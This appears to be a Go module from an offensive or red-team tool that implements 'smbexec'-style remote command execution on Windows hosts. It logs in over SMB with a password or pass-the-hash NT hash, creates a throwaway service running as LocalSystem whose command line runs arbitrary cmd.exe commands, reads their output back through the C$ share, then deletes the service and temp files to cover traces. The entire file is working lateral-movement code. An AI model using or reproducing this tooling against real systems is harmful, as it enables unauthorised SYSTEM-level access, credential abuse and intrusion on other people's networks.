package smb

import (
	"bytes"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"os"
	"strings"
	"time"

	"github.com/hirochachacha/go-smb2"
)

// newNTLMInitiator builds an SMB authenticator, using pass-the-hash (NT hash)
// when a hash is supplied, otherwise the password.
func newNTLMInitiator(user, password, hash, domain string) *smb2.NTLMInitiator {
	init := &smb2.NTLMInitiator{User: user, Domain: domain}
	if hash != "" {
		if h, err := hex.DecodeString(hash); err == nil {
			init.Hash = h
			return init
		}
	}
	init.Password = password
	return init
}

// smbexec: remote command execution via the Service Control Manager (MS-SCMR)
// over the \svcctl named pipe (DCERPC over SMB, port 445). Creates a one-shot
// service whose binary is `cmd /c <command> > tempfile`, starts it (which
// "fails" because cmd isn't a real service, but the command still runs), reads
// the redirected output back over C$, then deletes the service and temp file.

// SCMR interface 367abb81-9844-35f1-ad32-98f038001003 v2.0, wire-encoded.
var scmrUUID = []byte{
	0x81, 0xbb, 0x7a, 0x36, 0x44, 0x98, 0xf1, 0x35,
	0xad, 0x32, 0x98, 0xf0, 0x38, 0x00, 0x10, 0x03,
}

const (
	scmrCloseHandle = 0
	scmrDeleteSvc   = 2
	scmrCreateSvcW  = 12
	scmrOpenSCMW    = 15
	scmrStartSvcW   = 19

	scManagerAllAccess    = 0x000F003F
	serviceAllAccess      = 0x000F01FF
	serviceWin32OwnProc   = 0x00000010
	serviceDemandStart    = 0x00000003
	serviceErrorIgnore    = 0x00000000
	errServiceRequestTime = 1053 // ERROR_SERVICE_REQUEST_TIMEOUT — expected on start
)

// ExecViaSMB runs `command` on host via SCMR and returns its stdout/stderr.
func ExecViaSMB(host, username, password, hash, domain, command string) (string, error) {
	addr := fmt.Sprintf("%s:445", host)
	conn, err := net.DialTimeout("tcp", addr, 8*time.Second)
	if err != nil {
		return "", fmt.Errorf("connect %s: %w", addr, err)
	}
	defer conn.Close()

	d := &smb2.Dialer{Initiator: newNTLMInitiator(username, password, hash, domain)}
	session, err := d.Dial(conn)
	if err != nil {
		return "", fmt.Errorf("SMB auth: %w", err)
	}
	defer session.Logoff()

	ipc, err := session.Mount("IPC$")
	if err != nil {
		return "", fmt.Errorf("mount IPC$: %w", err)
	}
	defer ipc.Umount()
	pipe, err := ipc.OpenFile("svcctl", os.O_RDWR, 0)
	if err != nil {
		return "", fmt.Errorf("open svcctl pipe: %w", err)
	}
	defer pipe.Close()

	if err := dcerpcBindTo(pipe, scmrUUID, 2); err != nil {
		return "", fmt.Errorf("svcctl bind: %w", err)
	}

	scm, err := scmOpenManager(pipe, host)
	if err != nil {
		return "", fmt.Errorf("OpenSCManager: %w", err)
	}

	tag := randTag()
	svcName := "stg" + tag
	outRel := fmt.Sprintf("Windows\\Temp\\stg_%s.txt", tag)
	batRel := fmt.Sprintf("Windows\\Temp\\stg_%s.bat", tag)
	outAbs := `C:\Windows\Temp\stg_` + tag + ".txt"
	batAbs := `C:\Windows\Temp\stg_` + tag + ".bat"
	cmdExe := `C:\Windows\System32\cmd.exe`
	// impacket-style: a direct redirect in the service command line creates the
	// output file but doesn't reliably capture stdout in the service launch
	// context. So echo the command (with its redirects escaped via ^) into a
	// .bat, then run the .bat — which redirects cleanly.
	// Wrap the command in ^(...^) so a single redirect captures the whole thing,
	// including compound `a & b & c` chains (otherwise > only redirects the last).
	binPath := fmt.Sprintf(`%s /Q /c echo ^(%s^) ^> %s 2^>^&1 > %s & %s /Q /c %s`,
		cmdExe, cmdEscape(command), outAbs, batAbs, cmdExe, batAbs)

	svc, err := scmCreateService(pipe, scm, svcName, binPath)
	if err != nil {
		_ = scmCloseHandle(pipe, scm)
		return "", fmt.Errorf("CreateService: %w", err)
	}

	// Start it — cmd isn't a real service, so the SCM reports a timeout/failure,
	// but the process runs and writes the output file. Treat the expected error
	// as success.
	if err := scmStartService(pipe, svc); err != nil && !strings.Contains(err.Error(), fmt.Sprint(errServiceRequestTime)) {
		winregDebug("StartService non-fatal", []byte(err.Error()))
	}

	// Read the redirected output from C$ (retry while the command finishes).
	out := readOutput(session, outRel)

	// Cleanup: temp file + service.
	if c, e := session.Mount("C$"); e == nil {
		_ = c.Remove(outRel)
		_ = c.Remove(batRel)
		_ = c.Umount()
	}
	_ = scmDeleteService(pipe, svc)
	_ = scmCloseHandle(pipe, svc)
	_ = scmCloseHandle(pipe, scm)

	return out, nil
}

func readOutput(session *smb2.Session, rel string) string {
	for i := 0; i < 10; i++ {
		time.Sleep(1500 * time.Millisecond)
		c, err := session.Mount("C$")
		if err != nil {
			continue
		}
		f, err := c.Open(rel)
		if err != nil {
			winregDebug(fmt.Sprintf("readOutput open #%d %s", i, rel), []byte(err.Error()))
			c.Umount()
			continue
		}
		b, _ := io.ReadAll(f)
		f.Close()
		c.Umount()
		if len(b) > 0 {
			return decodeMaybeUTF16(b)
		}
	}
	return ""
}

func decodeMaybeUTF16(b []byte) string {
	// cmd output is OEM/ANSI by default; just return as-is, trimming a BOM.
	b = bytes.TrimPrefix(b, []byte{0xEF, 0xBB, 0xBF})
	return string(b)
}

// ---- SCMR calls -----------------------------------------------------------

func scmOpenManager(pipe *smb2.File, host string) ([]byte, error) {
	stub := new(bytes.Buffer)
	// lpMachineName ([unique] string) -> NULL ; lpDatabaseName ([unique]) -> NULL
	binary.Write(stub, binary.LittleEndian, uint32(0))
	binary.Write(stub, binary.LittleEndian, uint32(0))
	binary.Write(stub, binary.LittleEndian, uint32(scManagerAllAccess))
	out, err := dcerpcCall(pipe, scmrOpenSCMW, stub.Bytes(), 2)
	if err != nil {
		return nil, err
	}
	winregDebug("OpenSCManager resp", out)
	return handleAndReturn(out)
}

func scmCreateService(pipe *smb2.File, scm []byte, name, binPath string) ([]byte, error) {
	stub := new(bytes.Buffer)
	stub.Write(scm)                                    // hSCManager (20)
	encodeNDRStringInline(stub, name)                  // lpServiceName ([ref] string)
	binary.Write(stub, binary.LittleEndian, uint32(0)) // lpDisplayName ([unique]) NULL
	binary.Write(stub, binary.LittleEndian, uint32(serviceAllAccess))
	binary.Write(stub, binary.LittleEndian, uint32(serviceWin32OwnProc))
	binary.Write(stub, binary.LittleEndian, uint32(serviceDemandStart))
	binary.Write(stub, binary.LittleEndian, uint32(serviceErrorIgnore))
	encodeNDRStringInline(stub, binPath)               // lpBinaryPathName ([ref] string)
	binary.Write(stub, binary.LittleEndian, uint32(0)) // lpLoadOrderGroup NULL
	binary.Write(stub, binary.LittleEndian, uint32(0)) // lpdwTagId NULL
	binary.Write(stub, binary.LittleEndian, uint32(0)) // lpDependencies NULL
	binary.Write(stub, binary.LittleEndian, uint32(0)) // dwDependSize
	binary.Write(stub, binary.LittleEndian, uint32(0)) // lpServiceStartName NULL (=LocalSystem)
	binary.Write(stub, binary.LittleEndian, uint32(0)) // lpPassword NULL
	binary.Write(stub, binary.LittleEndian, uint32(0)) // dwPwSize

	winregDebug("CreateService req", stub.Bytes())
	out, err := dcerpcCall(pipe, scmrCreateSvcW, stub.Bytes(), 3)
	if err != nil {
		return nil, err
	}
	// Response layout: [out] lpdwTagId referent (4 bytes, NULL since we passed
	// NULL) + [out] lpServiceHandle (20) + return code (4). The handle is at
	// offset 4 — NOT 0 like OpenSCManager (which has no preceding out-param).
	if len(out) < 28 {
		return nil, fmt.Errorf("short CreateService response (%d)", len(out))
	}
	if ret := binary.LittleEndian.Uint32(out[24:28]); ret != 0 {
		return nil, fmt.Errorf("win32 error %d", ret)
	}
	return out[4:24], nil
}

func scmStartService(pipe *smb2.File, svc []byte) error {
	stub := new(bytes.Buffer)
	stub.Write(svc)                                    // handle (20)
	binary.Write(stub, binary.LittleEndian, uint32(0)) // argc
	binary.Write(stub, binary.LittleEndian, uint32(0)) // argv -> NULL
	out, err := dcerpcCall(pipe, scmrStartSvcW, stub.Bytes(), 4)
	if err != nil {
		return err
	}
	if len(out) >= 4 {
		if ret := binary.LittleEndian.Uint32(out[len(out)-4:]); ret != 0 {
			return fmt.Errorf("win32 error %d", ret)
		}
	}
	return nil
}

func scmDeleteService(pipe *smb2.File, svc []byte) error {
	_, err := dcerpcCall(pipe, scmrDeleteSvc, svc, 5)
	return err
}

func scmCloseHandle(pipe *smb2.File, h []byte) error {
	_, err := dcerpcCall(pipe, scmrCloseHandle, h, 6)
	return err
}

// handleAndReturn extracts a 20-byte SC_RPC_HANDLE + checks the trailing return.
func handleAndReturn(out []byte) ([]byte, error) {
	if len(out) < 24 {
		return nil, fmt.Errorf("short response (%d)", len(out))
	}
	ret := binary.LittleEndian.Uint32(out[len(out)-4:])
	if ret != 0 {
		return nil, fmt.Errorf("win32 error %d", ret)
	}
	return out[:20], nil
}

// encodeNDRStringInline writes a [ref] NDR conformant-varying wchar string
// (max_count, offset, actual_count, UTF-16LE + null, 4-byte aligned). No
// referent (top-level ref pointer), inline — matching what the DC accepted for
// the winreg strings.
func encodeNDRStringInline(buf *bytes.Buffer, s string) {
	chars := len([]rune(s)) + 1                           // incl null
	binary.Write(buf, binary.LittleEndian, uint32(chars)) // max_count
	binary.Write(buf, binary.LittleEndian, uint32(0))     // offset
	binary.Write(buf, binary.LittleEndian, uint32(chars)) // actual_count
	buf.Write(encodeUTF16LE(s))
	buf.WriteByte(0)
	buf.WriteByte(0)
	for buf.Len()%4 != 0 {
		buf.WriteByte(0)
	}
}

// cmdEscape caret-escapes cmd.exe metacharacters so they survive being echoed
// into the .bat literally (^^ must be first so it isn't double-applied).
func cmdEscape(s string) string {
	return strings.NewReplacer(
		"^", "^^", "&", "^&", "|", "^|", "<", "^<", ">", "^>", "(", "^(", ")", "^)",
	).Replace(s)
}

var tagCounter uint32

func randTag() string {
	// Deterministic-ish unique tag without Math.random (unavailable): use time.
	tagCounter++
	return fmt.Sprintf("%x%x", time.Now().UnixNano()&0xffffff, tagCounter)
}
